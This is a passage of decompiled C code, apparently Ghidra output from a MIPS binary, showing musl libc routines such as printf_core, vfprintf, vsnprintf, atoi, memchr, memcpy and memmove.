      out(param_1,auStack_118,0x100);
    }
    out(param_1,auStack_118,uVar2 & 0xff);
  }
  return;
}

// ---- printf_core @ 0004c1d0 ----
undefined4 printf_core(undefined4 param_1,char *param_2)

{
  char cVar1;
  undefined4 uVar2;
  char *local_a8;
  
  local_a8 = param_2;
  if (*param_2 == '\0') {
    return 0;
  }
  do {
    cVar1 = *local_a8;
    if (cVar1 == '\0') break;
    local_a8 = local_a8 + 1;
  } while (cVar1 != '%');
  uVar2 = FUN_0004c2d0();
  return uVar2;
}

// ---- FUN_0004c2d0 @ 0004c2d0 ----

undefined1 * FUN_0004c2d0(void)

{
  char cVar1;
  int *piVar2;
  int in_v1;
  uint uVar3;
  undefined1 *puVar4;
  int iVar5;
  uint uVar6;
  int iVar7;
  int in_t1;
  char *pcVar8;
  uint uVar9;
  int unaff_s1;
  undefined1 *puVar10;
  int unaff_s3;
  undefined1 *puVar11;
  undefined1 *puVar12;
  undefined1 *puVar13;
  int in_stack_00000018;
  char *in_stack_00000280;
  int in_stack_00000288;
  int in_stack_0000028c;
  int *in_stack_00000330;
  int in_stack_00000334;
  int in_stack_00000338;
  
  while ((*in_stack_00000280 == in_v1 && (in_stack_00000280[1] == in_v1))) {
    in_t1 = in_t1 + 1;
    in_stack_00000280 = in_stack_00000280 + 2;
  }
  puVar12 = (undefined1 *)(in_t1 - unaff_s3);
  if (0x7fffffff - in_stack_00000288 < (int)puVar12) {
LAB_0004ccb4:
    piVar2 = __errno_location();
    iVar7 = 0x4f;
  }
  else {
    iVar7 = 0x97e50;
    if (unaff_s1 != 0) {
      out(unaff_s1,unaff_s3,puVar12);
      iVar7 = in_stack_00000018;
    }
    if (puVar12 == (undefined1 *)0x0) {
      uVar9 = (int)in_stack_00000280[1] - 0x30;
      if ((uVar9 < 10) && (in_stack_00000280[2] == '$')) {
        in_stack_00000280 = in_stack_00000280 + 3;
        in_stack_0000028c = 1;
      }
      else {
        in_stack_00000280 = in_stack_00000280 + 1;
        uVar9 = 0xffffffff;
      }
      while( true ) {
        uVar3 = (int)*in_stack_00000280 - 0x20;
        if ((0x1f < uVar3) || ((0x12889U >> (uVar3 & 0x1f) & 1) == 0)) break;
        in_stack_00000280 = in_stack_00000280 + 1;
      }
      if (*in_stack_00000280 == 0x2a) {
        if (((int)in_stack_00000280[1] - 0x30U < 10) && (in_stack_00000280[2] == '$')) {
          *(undefined4 *)(in_stack_00000338 + in_stack_00000280[1] * 4 + -0xc0) = 10;
          puVar10 = *(undefined1 **)(in_stack_00000334 + in_stack_00000280[1] * 8 + -0x17c);
          in_stack_00000280 = in_stack_00000280 + 3;
          in_stack_0000028c = 1;
LAB_0004c41c:
          if ((int)puVar10 < 0) {
            puVar10 = (undefined1 *)-(int)puVar10;
          }
          goto LAB_0004c42c;
        }
        if (in_stack_0000028c == 0) {
          puVar10 = (undefined1 *)0x0;
          if (unaff_s1 != 0) {
            puVar10 = *(undefined1 **)*in_stack_00000330;
            *in_stack_00000330 = (int)((int *)*in_stack_00000330 + 1);
          }
          in_stack_00000280 = in_stack_00000280 + 1;
          goto LAB_0004c41c;
        }
      }
      else {
        puVar10 = (undefined1 *)getint(&stack0x00000280);
        iVar7 = in_stack_00000018;
        if ((int)puVar10 < 0) goto LAB_0004ccb4;
LAB_0004c42c:
        if (*in_stack_00000280 == '.') {
          if (in_stack_00000280[1] == '*') {
            if (((int)in_stack_00000280[2] - 0x30U < 10) && (in_stack_00000280[3] == '$')) {
              *(undefined4 *)(in_stack_00000338 + in_stack_00000280[2] * 4 + -0xc0) = 10;
              puVar13 = *(undefined1 **)(in_stack_00000334 + in_stack_00000280[2] * 8 + -0x17c);
              in_stack_00000280 = in_stack_00000280 + 4;
            }
            else {
              if (in_stack_0000028c != 0) goto LAB_0004c568;
              puVar13 = (undefined1 *)0x0;
              if (unaff_s1 != 0) {
                puVar13 = *(undefined1 **)*in_stack_00000330;
                *in_stack_00000330 = (int)((undefined4 *)*in_stack_00000330 + 1);
              }
              in_stack_00000280 = in_stack_00000280 + 2;
            }
          }
          else {
            in_stack_00000280 = in_stack_00000280 + 1;
            puVar13 = (undefined1 *)getint(&stack0x00000280);
            iVar7 = in_stack_00000018;
          }
        }
        else {
          puVar13 = (undefined1 *)0xffffffff;
        }
        uVar3 = 0;
        do {
          pcVar8 = in_stack_00000280;
          uVar6 = uVar3;
          if (0x39 < (int)*pcVar8 - 0x41U) goto LAB_0004c568;
          in_stack_00000280 = pcVar8 + 1;
          uVar3 = (uint)*(byte *)(uVar6 * 0x3a + *(int *)(iVar7 + -0x7e80) + (int)*pcVar8 + -0x2e39)
          ;
        } while (uVar3 - 1 < 8);
        if (uVar3 != 0) {
          if (uVar3 == 0x1b) {
            if (uVar9 != 0xffffffff) goto LAB_0004c568;
LAB_0004c530:
            in_stack_00000018 = iVar7;
            if (unaff_s1 == 0) goto LAB_0004c274;
          }
          else {
            if (uVar9 != 0xffffffff) {
              *(uint *)(in_stack_00000338 + uVar9 * 4) = uVar3;
              goto LAB_0004c530;
            }
            if (unaff_s1 == 0) {
              return (undefined1 *)0x0;
            }
            pop_arg(&stack0x00000270,uVar3,in_stack_00000330);
          }
          uVar9 = (uint)*pcVar8;
          if ((uVar6 != 0) && ((uVar9 & 0xf) == 3)) {
            uVar9 = uVar9 & 0xffffffdf;
          }
          if (uVar9 - 0x41 < 0x38) {
            puVar12 = (undefined1 *)
                      (*(code *)(*(int *)(*(int *)(in_stack_00000018 + -0x7e80) + -0x2f08 +
                                         (uVar9 - 0x41) * 4) + in_stack_00000018))();
            return puVar12;
          }
          iVar7 = *(int *)(in_stack_00000018 + -0x7e80);
          puVar11 = &stack0x00000240 + -unaff_s3;
          puVar4 = puVar11;
          if ((int)puVar11 < (int)puVar13) {
            puVar4 = puVar13;
          }
          if ((int)puVar4 < -0x80000000) {
            puVar12 = puVar4;
            if ((int)puVar4 < (int)puVar10) {
              puVar12 = puVar10;
            }
            if ((int)puVar12 <= 0x7fffffff - in_stack_00000288) {
              pad(unaff_s1,0x20,puVar12,puVar4);
              out(unaff_s1,iVar7 + -0x2f44,0);
              pad(unaff_s1,0x30,puVar12,puVar4);
              pad(unaff_s1,0x30,puVar4,puVar11);
              out(unaff_s1,unaff_s3,puVar11);
              pad(unaff_s1,0x20,puVar12,puVar4);
              goto LAB_0004c274;
            }
          }
          goto LAB_0004ccb4;
        }
      }
    }
    else {
LAB_0004c274:
      if (*in_stack_00000280 != '\0') {
        do {
          cVar1 = *in_stack_00000280;
          if (cVar1 == '\0') break;
          in_stack_00000280 = in_stack_00000280 + 1;
        } while (cVar1 != '%');
        puVar12 = (undefined1 *)FUN_0004c2d0();
        return puVar12;
      }
      if (unaff_s1 != 0) {
        return puVar12 + in_stack_00000288;
      }
      if (in_stack_0000028c == 0) {
        return (undefined1 *)0x0;
      }
      iVar7 = 10;
      while (iVar5 = *(int *)(in_stack_00000338 + in_stack_0000028c * 4), iVar5 != 0) {
        pop_arg(in_stack_00000334 + in_stack_0000028c * 8,iVar5,in_stack_00000330);
        in_stack_0000028c = in_stack_0000028c + 1;
        if (in_stack_0000028c == iVar7) {
          return (undefined1 *)0x1;
        }
      }
      while (*(int *)(in_stack_00000338 + in_stack_0000028c * 4) == 0) {
        in_stack_0000028c = in_stack_0000028c + 1;
        if (in_stack_0000028c == 10) {
          return (undefined1 *)0x1;
        }
      }
    }
LAB_0004c568:
    piVar2 = __errno_location();
    iVar7 = 0x16;
  }
  *piVar2 = iVar7;
  return (undefined1 *)0xffffffff;
}

// ---- vfprintf @ 0004dfd8 ----

int vfprintf(FILE *__s,char *__format,__gnuc_va_list __arg)

{
  int iVar1;
  uint uVar2;
  int iVar3;
  int iVar4;
  char *pcVar5;
  char acStack_100 [80];
  undefined1 auStack_b0 [80];
  undefined1 auStack_60 [40];
  __gnuc_va_list local_38 [2];
  undefined1 *local_30;
  
  memset(auStack_60,0,0x28);
  local_30 = auStack_b0;
  local_38[0] = __arg;
  iVar1 = printf_core(0,__format,local_38,local_30,auStack_60);
  if (iVar1 < 0) {
    return -1;
  }
  iVar1 = 0;
  if (-1 < *(int *)&__s->field_0x4c) {
    iVar1 = __lockfile(__s);
  }
  uVar2 = __s->_flags;
  if ((int)__s->_lock < 1) {
    __s->_flags = uVar2 & 0xffffffdf;
  }
  if (__s->_markers == (_IO_marker *)0x0) {
    pcVar5 = __s->_IO_save_end;
    __s->_IO_save_end = acStack_100;
    __s->_markers = (_IO_marker *)0x50;
    __s->_IO_write_base = (char *)0x0;
    __s->_IO_buf_base = (char *)0x0;
    __s->_IO_write_ptr = (char *)0x0;
LAB_0004e0f0:
    iVar3 = __towrite(__s);
    iVar4 = -1;
    if (iVar3 != 0) goto LAB_0004e130;
  }
  else {
    pcVar5 = __s->_IO_write_base;
    if (pcVar5 == (char *)0x0) goto LAB_0004e0f0;
    pcVar5 = (char *)0x0;
  }
  iVar4 = printf_core(__s,__format,local_38,local_30,auStack_60);
LAB_0004e130:
  if (pcVar5 != (char *)0x0) {
    (*(code *)__s->_IO_save_base)(__s,0,0);
    if (__s->_IO_write_ptr == (char *)0x0) {
      iVar4 = -1;
    }
    __s->_IO_save_end = pcVar5;
    __s->_markers = (_IO_marker *)0x0;
    __s->_IO_write_base = (char *)0x0;
    __s->_IO_buf_base = (char *)0x0;
    __s->_IO_write_ptr = (char *)0x0;
  }
  if ((__s->_flags & 0x20U) != 0) {
    iVar4 = -1;
  }
  __s->_flags = uVar2 & 0x20 | __s->_flags;
  if (iVar1 != 0) {
    __unlockfile(__s);
  }
  return iVar4;
}

// ---- sn_write @ 0004e1f0 ----

uint sn_write(int param_1,void *param_2,uint param_3)

{
  int *piVar1;
  uint uVar2;
  
  piVar1 = *(int **)(param_1 + 0x54);
  uVar2 = *(int *)(param_1 + 0x14) - (int)*(void **)(param_1 + 0x1c);
  if ((uint)piVar1[1] < uVar2) {
    uVar2 = piVar1[1];
  }
  if (uVar2 != 0) {
    memcpy((void *)*piVar1,*(void **)(param_1 + 0x1c),uVar2);
    *piVar1 = *piVar1 + uVar2;
    piVar1[1] = piVar1[1] - uVar2;
  }
  uVar2 = piVar1[1];
  if (param_3 < (uint)piVar1[1]) {
    uVar2 = param_3;
  }
  if (uVar2 != 0) {
    memcpy((void *)*piVar1,param_2,uVar2);
    *piVar1 = *piVar1 + uVar2;
    piVar1[1] = piVar1[1] - uVar2;
  }
  *(undefined1 *)*piVar1 = 0;
  *(undefined4 *)(param_1 + 0x1c) = *(undefined4 *)(param_1 + 0x2c);
  *(undefined4 *)(param_1 + 0x14) = *(undefined4 *)(param_1 + 0x2c);
  return param_3;
}

// ---- vsnprintf @ 0004e30c ----

int vsnprintf(char *__s,size_t __maxlen,char *__format,__gnuc_va_list __arg)

{
  FILE *__s_00;
  int *piVar1;
  int iVar2;
  char *pcVar3;
  undefined1 auStack_b8 [36];
  undefined *local_94;
  undefined1 *local_8c;
  undefined4 local_6c;
  undefined4 local_68;
  char **local_64;
  char *local_28;
  int local_24;
  char acStack_20 [4];
  undefined1 auStack_1c [8];
  
  pcVar3 = acStack_20;
  if (__maxlen != 0) {
    pcVar3 = __s;
  }
  local_24 = 0;
  if (__maxlen != 0) {
    local_24 = __maxlen - 1;
  }
  local_28 = pcVar3;
  __s_00 = (FILE *)memset(auStack_b8,0,0x90);
  local_94 = PTR_LAB_0009076c + -0x1e10;
  local_8c = auStack_1c;
  local_6c = 0xffffffff;
  local_68 = 0xffffffff;
  local_64 = &local_28;
  if ((int)__maxlen < 0) {
    piVar1 = __errno_location();
    *piVar1 = 0x4f;
    iVar2 = -1;
  }
  else {
    *pcVar3 = '\0';
    iVar2 = vfprintf(__s_00,__format,__arg);
  }
  return iVar2;
}

// ---- string_read @ 0004e400 ----

size_t string_read(int param_1,void *param_2,uint param_3)

{
  void *pvVar1;
  void *__s;
  uint __n;
  uint __n_00;
  
  __s = *(void **)(param_1 + 0x54);
  __n = param_3 + 0x100;
  pvVar1 = memchr(__s,0,__n);
  if (pvVar1 != (void *)0x0) {
    __n = (int)pvVar1 - (int)__s;
  }
  __n_00 = __n;
  if (param_3 < __n) {
    __n_00 = param_3;
  }
  memcpy(param_2,__s,__n_00);
  *(uint *)(param_1 + 4) = (int)__s + __n_00;
  *(uint *)(param_1 + 8) = (int)__s + __n;
  *(uint *)(param_1 + 0x54) = (int)__s + __n;
  return __n_00;
}

// ---- vsscanf @ 0004e4c8 ----

int vsscanf(char *__s,char *__format,__gnuc_va_list __arg)

{
  FILE *__s_00;
  int iVar1;
  undefined1 auStack_a0 [32];
  undefined *local_80;
  char *local_74;
  undefined4 local_54;
  char *local_4c;
  
  __s_00 = (FILE *)memset(auStack_a0,0,0x90);
  local_80 = PTR_LAB_0009076c + -0x1c00;
  local_54 = 0xffffffff;
  local_74 = __s;
  local_4c = __s;
  iVar1 = vfscanf(__s_00,__format,__arg);
  return iVar1;
}

// ---- atoi @ 0004e55c ----

int atoi(char *__nptr)

{
  bool bVar1;
  int iVar2;
  
  while( true ) {
    iVar2 = (int)*__nptr;
    if ((iVar2 != 0x20) && (4 < iVar2 - 9U)) break;
    __nptr = __nptr + 1;
  }
  if (iVar2 == 0x2b) {
    bVar1 = false;
  }
  else {
    bVar1 = false;
    if (iVar2 != 0x2d) goto LAB_0004e594;
    bVar1 = true;
  }
  __nptr = __nptr + 1;
LAB_0004e594:
  iVar2 = 0;
  for (; (int)*__nptr - 0x30U < 10; __nptr = __nptr + 1) {
    iVar2 = iVar2 * 10 - ((int)*__nptr - 0x30U);
  }
  if (!bVar1) {
    iVar2 = -iVar2;
  }
  return iVar2;
}

// ---- atol @ 0004e5ec ----

long atol(char *__nptr)

{
  bool bVar1;
  int iVar2;
  
  while( true ) {
    iVar2 = (int)*__nptr;
    if ((iVar2 != 0x20) && (4 < iVar2 - 9U)) break;
    __nptr = __nptr + 1;
  }
  if (iVar2 == 0x2b) {
    bVar1 = false;
  }
  else {
    bVar1 = false;
    if (iVar2 != 0x2d) goto LAB_0004e624;
    bVar1 = true;
  }
  __nptr = __nptr + 1;
LAB_0004e624:
  iVar2 = 0;
  for (; (int)*__nptr - 0x30U < 10; __nptr = __nptr + 1) {
    iVar2 = iVar2 * 10 - ((int)*__nptr - 0x30U);
  }
  if (!bVar1) {
    iVar2 = -iVar2;
  }
  return iVar2;
}

// ---- wrapper_cmp @ 0004e67c ----

void wrapper_cmp(undefined4 param_1,undefined4 param_2,code *UNRECOVERED_JUMPTABLE)

{
  (*UNRECOVERED_JUMPTABLE)();
  return;
}

// ---- qsort @ 0004e688 ----

void qsort(void *__base,size_t __nmemb,size_t __size,__compar_fn_t __compar)

{
  qsort_r(__base,__nmemb,__size,(__compar_d_fn_t)(PTR_LAB_0009076c + -0x1984),__compar);
  return;
}

// ---- strtox @ 0004e6c4 ----

void strtox(int param_1,int *param_2,undefined4 param_3)

{
  undefined1 auStack_a8 [4];
  int local_a4;
  undefined4 local_a0;
  int local_7c;
  int local_2c;
  undefined1 *local_18;
  
  local_18 = auStack_a8;
  local_a0 = 0xffffffff;
  local_a4 = param_1;
  local_7c = param_1;
  __shlim(local_18,param_2,0,0);
  __intscan(local_18,param_3,1);
  if (param_2 != (int *)0x0) {
    *param_2 = param_1 + (local_a4 - local_7c) + local_2c;
  }
  return;
}

// ---- strtoull @ 0004e784 ----

ulonglong strtoull(char *__nptr,char **__endptr,int __base)

{
  ulonglong uVar1;
  
  uVar1 = strtox();
  return uVar1;
}

// ---- strtoul @ 0004e7cc ----

ulong strtoul(char *__nptr,char **__endptr,int __base)

{
  ulong extraout_v1;
  
  strtox();
  return extraout_v1;
}

// ---- strtol @ 0004e814 ----

long strtol(char *__nptr,char **__endptr,int __base)

{
  long extraout_v1;
  
  strtox();
  return extraout_v1;
}

// ---- memchr @ 0004e85c ----

void * memchr(void *__s,int __c,size_t __n)

{
  uint uVar1;
  uint *puVar2;
  uint *puVar3;
  uint uVar4;
  uint uVar5;
  
  uVar4 = __c & 0xff;
  uVar1 = (uint)__s & 3;
  while (uVar1 != 0) {
    if (__n == 0) {
      return (void *)0x0;
    }
    if (*__s == uVar4) goto LAB_0004e91c;
    __s = (void *)((int)__s + 1);
    __n = __n - 1;
    uVar1 = (uint)__s & 3;
  }
  if (__n == 0) {
    return (void *)0x0;
  }
  if ((*__s != uVar4) && (3 < __n)) {
    do {
      uVar1 = uVar4 * 0x1010101 ^ *__s;
      uVar5 = __n - 4;
      if ((uVar1 + 0xfefefeff & ~uVar1 & 0x80808080) != 0) goto LAB_0004e91c;
      __s = (void *)((int)__s + 4);
      __n = uVar5;
    } while (3 < uVar5);
    if (uVar5 == 0) {
      return (void *)0x0;
    }
  }
LAB_0004e91c:
  puVar2 = (uint *)__s;
  do {
    puVar3 = (uint *)((int)puVar2 + 1);
    if (*(byte *)puVar2 == uVar4) {
      return puVar2;
    }
    puVar2 = puVar3;
  } while (puVar3 != (uint *)((int)__s + __n));
  return (void *)0x0;
}

// ---- memcmp @ 0004e95c ----

int memcmp(void *__s1,void *__s2,size_t __n)

{
  byte bVar1;
  byte *pbVar2;
  
  pbVar2 = (byte *)((int)__s2 + __n);
  if (__n != 0) {
    do {
      bVar1 = *__s2;
      __s2 = (void *)((int)__s2 + 1);
      if ((uint)*__s1 != (uint)bVar1) {
        return (uint)*__s1 - (uint)bVar1;
      }
      __s1 = (void *)((int)__s1 + 1);
    } while ((byte *)__s2 != pbVar2);
  }
  return 0;
}

// ---- memcpy @ 0004e998 ----

void * memcpy(void *__dest,void *__src,size_t __n)

{
  undefined1 uVar1;
  undefined1 uVar2;
  undefined1 uVar3;
  undefined1 uVar4;
  undefined1 uVar5;
  undefined1 uVar6;
  undefined1 uVar7;
  undefined1 uVar8;
  undefined1 uVar9;
  undefined1 uVar10;
  undefined1 uVar11;
  undefined1 uVar12;
  void *pvVar13;
  uint *puVar14;
  uint *puVar15;
  uint uVar16;
  uint uVar17;
  uint uVar18;
  uint uVar19;
  undefined1 *puVar20;
  uint uVar21;
  int iVar22;
  uint uVar23;
  
  pvVar13 = __dest;
  if (((uint)__src & 3) == 0) {
LAB_0004e9d4:
    uVar16 = (uint)__dest & 3;
    if (uVar16 != 0) {
      if (0x1f < __n) {
        uVar1 = *__src;
        uVar17 = *__src;
        if (uVar16 == 2) {
          uVar16 = __n - 0x14 >> 4;
          uVar2 = *(undefined1 *)((int)__src + 1);
          *(undefined1 *)__dest = uVar1;
          *(undefined1 *)((int)__dest + 1) = uVar2;
          puVar14 = (uint *)((int)__dest + 2);
          puVar20 = (undefined1 *)((int)__src + 2);
          do {
            uVar19 = *(uint *)(puVar20 + 2);
            uVar23 = *(uint *)(puVar20 + 6);
            uVar18 = *(uint *)(puVar20 + 10);
            uVar21 = uVar17 << 0x10;
            uVar17 = *(uint *)(puVar20 + 0xe);
            *puVar14 = uVar21 | uVar19 >> 0x10;
            puVar14[1] = uVar19 << 0x10 | uVar23 >> 0x10;
            puVar14[2] = uVar23 << 0x10 | uVar18 >> 0x10;
            puVar14[3] = uVar18 << 0x10 | uVar17 >> 0x10;
            puVar14 = puVar14 + 4;
            puVar20 = puVar20 + 0x10;
          } while (puVar14 != (uint *)((int)__dest + uVar16 * 0x10 + 0x12));
          __n = (__n - 0x12) + uVar16 * -0x10;
          __dest = (uint *)((int)__dest + 2) + (uVar16 + 1) * 4;
          __src = (undefined1 *)((int)__src + 2) + (uVar16 + 1) * 0x10;
        }
        else {
          uVar23 = __n - 0x14 >> 4;
          if (uVar16 == 3) {
            *(undefined1 *)__dest = uVar1;
            puVar14 = (uint *)((int)__dest + 1);
            puVar20 = (undefined1 *)((int)__src + 1);
            do {
              uVar19 = *(uint *)(puVar20 + 3);
              uVar18 = *(uint *)(puVar20 + 7);
              uVar16 = *(uint *)(puVar20 + 0xb);
              uVar21 = uVar17 << 8;
              uVar17 = *(uint *)(puVar20 + 0xf);
              *puVar14 = uVar21 | uVar19 >> 0x18;
              puVar14[1] = uVar19 << 8 | uVar18 >> 0x18;
              puVar14[2] = uVar18 << 8 | uVar16 >> 0x18;
              puVar14[3] = uVar16 << 8 | uVar17 >> 0x18;
              puVar14 = puVar14 + 4;
              puVar20 = puVar20 + 0x10;
            } while (puVar14 != (uint *)((int)__dest + uVar23 * 0x10 + 0x11));
            __n = (__n - 0x11) + uVar23 * -0x10;
            __dest = (uint *)((int)__dest + 1) + (uVar23 + 1) * 4;
            __src = (undefined1 *)((int)__src + 1) + (uVar23 + 1) * 0x10;
          }
          else {
            uVar2 = *(undefined1 *)((int)__src + 1);
            uVar3 = *(undefined1 *)((int)__src + 2);
            *(undefined1 *)__dest = uVar1;
            *(undefined1 *)((int)__dest + 1) = uVar2;
            *(undefined1 *)((int)__dest + 2) = uVar3;
            puVar14 = (uint *)((int)__dest + 3);
            puVar20 = (undefined1 *)((int)__src + 3);
            do {
              uVar19 = *(uint *)(puVar20 + 1);
              uVar18 = *(uint *)(puVar20 + 5);
              uVar16 = *(uint *)(puVar20 + 9);
              uVar21 = uVar17 << 0x18;
              uVar17 = *(uint *)(puVar20 + 0xd);
              *puVar14 = uVar21 | uVar19 >> 8;
              puVar14[1] = uVar19 << 0x18 | uVar18 >> 8;
              puVar14[2] = uVar18 << 0x18 | uVar16 >> 8;
              puVar14[3] = uVar16 << 0x18 | uVar17 >> 8;
              puVar14 = puVar14 + 4;
              puVar20 = puVar20 + 0x10;
            } while (puVar14 != (uint *)((int)__dest + uVar23 * 0x10 + 0x13));
            __n = (__n - 0x13) + uVar23 * -0x10;
            __dest = (uint *)((int)__dest + 3) + (uVar23 + 1) * 4;
            __src = (undefined1 *)((int)__src + 3) + (uVar23 + 1) * 0x10;
          }
        }
      }
      if ((__n & 0x10) != 0) {
        uVar1 = *(undefined1 *)((int)__src + 0xe);
        *(undefined1 *)__dest = *__src;
        uVar2 = *(undefined1 *)((int)__src + 5);
        *(undefined1 *)((int)__dest + 1) = *(undefined1 *)((int)__src + 1);
        uVar3 = *(undefined1 *)((int)__src + 6);
        *(undefined1 *)((int)__dest + 2) = *(undefined1 *)((int)__src + 2);
        uVar4 = *(undefined1 *)((int)__src + 7);
        uVar5 = *(undefined1 *)((int)__src + 8);
        uVar6 = *(undefined1 *)((int)__src + 9);
        uVar7 = *(undefined1 *)((int)__src + 10);
        uVar8 = *(undefined1 *)((int)__src + 0xb);
        uVar9 = *(undefined1 *)((int)__src + 0xc);
        uVar10 = *(undefined1 *)((int)__src + 0xd);
        uVar11 = *(undefined1 *)((int)__src + 0xf);
        *(char *)((int)__dest + 3) = (char)*__src;
        uVar12 = *(undefined1 *)((int)__src + 4);
        *(undefined1 *)((int)__dest + 0xe) = uVar1;
        *(undefined1 *)((int)__dest + 4) = uVar12;
        *(undefined1 *)((int)__dest + 5) = uVar2;
        *(undefined1 *)((int)__dest + 6) = uVar3;
        *(undefined1 *)((int)__dest + 7) = uVar4;
        *(undefined1 *)((int)__dest + 8) = uVar5;
        *(undefined1 *)((int)__dest + 9) = uVar6;
        *(undefined1 *)((int)__dest + 10) = uVar7;
        *(undefined1 *)((int)__dest + 0xb) = uVar8;
        *(undefined1 *)((int)__dest + 0xc) = uVar9;
        *(undefined1 *)((int)__dest + 0xd) = uVar10;
        __src = (void *)((int)__src + 0x10);
        *(undefined1 *)((int)__dest + 0xf) = uVar11;
        __dest = (uint *)((int)__dest + 0x10);
      }
      puVar14 = (uint *)__dest;
      if ((__n & 8) != 0) {
        uVar1 = *__src;
        uVar2 = *(undefined1 *)((int)__src + 1);
        uVar3 = *(undefined1 *)((int)__src + 2);
        uVar16 = *__src;
        uVar4 = *(undefined1 *)((int)__src + 4);
        uVar5 = *(undefined1 *)((int)__src + 5);
        uVar6 = *(undefined1 *)((int)__src + 7);
        *(undefined1 *)((int)__dest + 6) = *(undefined1 *)((int)__src + 6);
        *(undefined1 *)__dest = uVar1;
        *(undefined1 *)((int)__dest + 1) = uVar2;
        *(undefined1 *)((int)__dest + 2) = uVar3;
        *(char *)((int)__dest + 3) = (char)uVar16;
        *(undefined1 *)((int)__dest + 4) = uVar4;
        *(undefined1 *)((int)__dest + 5) = uVar5;
        __src = (void *)((int)__src + 8);
        puVar14 = (uint *)((int)__dest + 8);
        *(undefined1 *)((int)__dest + 7) = uVar6;
      }
      puVar15 = puVar14;
      if ((__n & 4) != 0) {
        uVar1 = *__src;
        uVar2 = *(undefined1 *)((int)__src + 1);
        uVar16 = *__src;
        *(undefined1 *)((int)puVar14 + 2) = *(undefined1 *)((int)__src + 2);
        *(undefined1 *)puVar14 = uVar1;
        *(undefined1 *)((int)puVar14 + 1) = uVar2;
        __src = (void *)((int)__src + 4);
        puVar15 = puVar14 + 1;
        *(char *)((int)puVar14 + 3) = (char)uVar16;
      }
      puVar14 = puVar15;
      if ((__n & 2) != 0) {
        uVar1 = *(undefined1 *)((int)__src + 1);
        *(undefined1 *)puVar15 = *__src;
        __src = (void *)((int)__src + 2);
        puVar14 = (uint *)((int)puVar15 + 2);
        *(undefined1 *)((int)puVar15 + 1) = uVar1;
      }
      if ((__n & 1) != 0) {
        *(undefined1 *)puVar14 = *__src;
      }
      return pvVar13;
    }
    if (0xf < __n) {
      iVar22 = (__n - 0x10 >> 4) + 1;
      puVar15 = (uint *)((int)__dest + iVar22 * 4 * 4);
      puVar14 = (uint *)__src;
      do {
        uVar17 = puVar14[2];
        uVar16 = puVar14[3];
        uVar23 = *puVar14;
        *(uint *)((int)__dest + 4) = puVar14[1];
        *(uint *)__dest = uVar23;
        *(uint *)((int)__dest + 8) = uVar17;
        *(uint *)((int)__dest + 0xc) = uVar16;
        __dest = (void *)((int)__dest + 0x10);
        puVar14 = puVar14 + 4;
      } while (puVar15 != (uint *)__dest);
      __n = __n & 0xf;
      __src = (void *)((int)__src + iVar22 * 4 * 4);
      __dest = puVar15;
    }
    if ((__n & 8) != 0) {
      uVar16 = *__src;
      *(uint *)((int)__dest + 4) = *(uint *)((int)__src + 4);
      *(uint *)__dest = uVar16;
      __src = (void *)((int)__src + 8);
      __dest = (void *)((int)__dest + 8);
    }
    puVar14 = (uint *)__dest;
    if ((__n & 4) != 0) {
      uVar16 = *__src;
      puVar14 = (uint *)((int)__dest + 4);
      __src = (void *)((int)__src + 4);
      *(uint *)__dest = uVar16;
    }
    puVar15 = puVar14;
    if ((__n & 2) != 0) {
      uVar1 = *(undefined1 *)((int)__src + 1);
      *(undefined1 *)puVar14 = *__src;
      __src = (void *)((int)__src + 2);
      puVar15 = (uint *)((int)puVar14 + 2);
      *(undefined1 *)((int)puVar14 + 1) = uVar1;
    }
    if ((__n & 1) != 0) {
      *(undefined1 *)puVar15 = *__src;
      return pvVar13;
    }
  }
  else if (__n != 0) {
    __src = (void *)((int)__src + 1);
    puVar14 = (uint *)__dest;
    do {
      __dest = (void *)((int)puVar14 + 1);
      __n = __n - 1;
      *(undefined1 *)puVar14 = *(undefined1 *)((int)__src + -1);
      if (((uint)__src & 3) == 0) goto LAB_0004e9d4;
      __src = (void *)((int)__src + 1);
      puVar14 = (uint *)__dest;
    } while (__n != 0);
  }
  return pvVar13;
}

// ---- memmove @ 0004ee48 ----

void * memmove(void *__dest,void *__src,size_t __n)

{
  bool bVar1;
  undefined1 uVar2;
  void *pvVar3;
  undefined4 *puVar4;
  uint uVar5;
  undefined1 *puVar6;
  uint uVar7;
  undefined4 *puVar8;
  undefined4 *puVar9;
  undefined1 *puVar10;
  undefined4 uVar11;
  int iVar12;
  
  pvVar3 = __dest;
  if (__dest != __src) {
    if ((int)__src + (-(int)__dest - __n) <= __n * -2) {
      pvVar3 = memcpy(__dest,__src,__n);
      return pvVar3;
    }
    uVar5 = ((uint)__dest ^ (uint)__src) & 3;
    if (__dest < __src) {
      if (uVar5 == 0) {
        if (((uint)__dest & 3) != 0) {
          bVar1 = __n == 0;
          __n = __n - 1;
          puVar4 = (undefined4 *)__dest;
          if (bVar1) {
            return pvVar3;
          }
          while( true ) {
            uVar2 = *__src;
            __dest = (void *)((int)puVar4 + 1);
            __src = (void *)((int)__src + 1);
            *(undefined1 *)puVar4 = uVar2;
            if (((uint)__dest & 3) == 0) break;
            __n = __n - 1;
            puVar4 = (undefined4 *)__dest;
            if (__n == 0xffffffff) {
              return pvVar3;
            }
          }
        }
        if (3 < __n) {
          iVar12 = (__n - 4 >> 2) + 1;
          puVar4 = (undefined4 *)__src;
          puVar8 = (undefined4 *)__dest;
          do {
            uVar11 = *puVar4;
            puVar9 = puVar8 + 1;
            puVar4 = puVar4 + 1;
            *puVar8 = uVar11;
            puVar8 = puVar9;
          } while (puVar9 != (undefined4 *)((int)__dest + iVar12 * 4));
          __n = __n & 3;
          __src = (void *)((int)__src + iVar12 * 4);
          __dest = (undefined4 *)((int)__dest + iVar12 * 4);
        }
      }
      puVar6 = (undefined1 *)((int)__src + 1);
      if (__n != 0) {
        uVar5 = __n - 1;
        if (((uint)((int)__dest - (int)puVar6) < 3 || (((uint)__dest | (uint)__src) & 3) != 0) ||
           (uVar5 < 7)) {
          while( true ) {
            *(undefined1 *)__dest = puVar6[-1];
            if (puVar6 == (undefined1 *)((int)__src + __n)) break;
            puVar6 = puVar6 + 1;
            __dest = (undefined4 *)((int)__dest + 1);
          }
          return pvVar3;
        }
        puVar4 = (undefined4 *)__src;
        puVar8 = (undefined4 *)__dest;
        do {
          uVar11 = *puVar4;
          puVar4 = puVar4 + 1;
          *puVar8 = uVar11;
          puVar8 = puVar8 + 1;
        } while (puVar4 != (undefined4 *)((__n & 0xfffffffc) + (int)__src));
        uVar7 = __n & 0xfffffffc;
        puVar6 = (undefined1 *)((int)__dest + uVar7);
        puVar10 = (undefined1 *)((int)__src + uVar7);
        if (__n != uVar7) {
          *puVar6 = *puVar10;
